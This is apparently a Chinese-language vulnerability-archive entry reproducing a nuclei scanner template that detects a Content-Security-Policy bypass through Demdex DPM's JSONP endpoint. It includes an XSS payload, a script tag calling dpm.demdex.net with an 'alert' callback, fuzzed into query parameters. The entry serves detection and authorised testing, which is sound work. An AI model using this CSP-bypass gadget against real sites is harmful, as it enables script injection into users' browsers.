---
title: 'demdex-dpm-csp-bypass: Content-Security-Policy Bypass - Demdex DPM'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Demdex DPM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/demdex-dpm-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/X42sBlQQxOj6qrGNsZzXQNRObXRQw7Qre6p33h886KnAxGmxtEzviqoMCz3uiJsL65wgdCpUHqgKE-wpBdEqNYx5y8U3zlAbotZ2zfPpDJ_YbjnV
references:
- https://s4e.io/tools/demdex-dpm-content-security-policy-bypass-scanner
- https://experienceleaguecommunities.adobe.com/t5/adobe-experience-manager/csp-violations-from-demdex-net-amp-tt-omtrdc-net-while-these/m-p/381417
- https://webanalyticsfordevelopers.com/2017/10/03/csp-and-the-experience-cloud/
- https://help.rollworks.com/hc/en-us/articles/6911827198221-Pixel-Troubleshooting-CSP-Errors
- https://github.com/AdAway/adaway.github.io/issues/362
---

# demdex-dpm-csp-bypass: Content-Security-Policy Bypass - Demdex DPM

> 数据来源：[BiuPoC](https://poc.biu.life/ti/X42sBlQQxOj6qrGNsZzXQNRObXRQw7Qre6p33h886KnAxGmxtEzviqoMCz3uiJsL65wgdCpUHqgKE-wpBdEqNYx5y8U3zlAbotZ2zfPpDJ_YbjnV) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Demdex DPM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: demdex-dpm-csp-bypass

info:
  name: Content-Security-Policy Bypass - Demdex DPM
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,demdex-dpm,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "demdex.net"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: demdex_dpm_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://dpm.demdex.net/id?d_cb=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "demdex_dpm_csp_xss == true"
# digest: 4b0a0048304602210095ffd5fc0397b125cc374ac5f7b3e85827f3230b426c1e104dfaa5242dc570f0022100d460c263bac9b375322ebfac805fcc7402719492c9ccadc31834421b7d38c827:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_demdex-dpm-csp-bypass-content-security-policy-bypass-demdex-dpm.yaml`](../../pocs/2025/2025_demdex-dpm-csp-bypass-content-security-policy-bypass-demdex-dpm.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/demdex-dpm-csp-bypass.yaml
- https://s4e.io/tools/demdex-dpm-content-security-policy-bypass-scanner
- https://experienceleaguecommunities.adobe.com/t5/adobe-experience-manager/csp-violations-from-demdex-net-amp-tt-omtrdc-net-while-these/m-p/381417
- https://webanalyticsfordevelopers.com/2017/10/03/csp-and-the-experience-cloud/
- https://help.rollworks.com/hc/en-us/articles/6911827198221-Pixel-Troubleshooting-CSP-Errors
- https://github.com/AdAway/adaway.github.io/issues/362
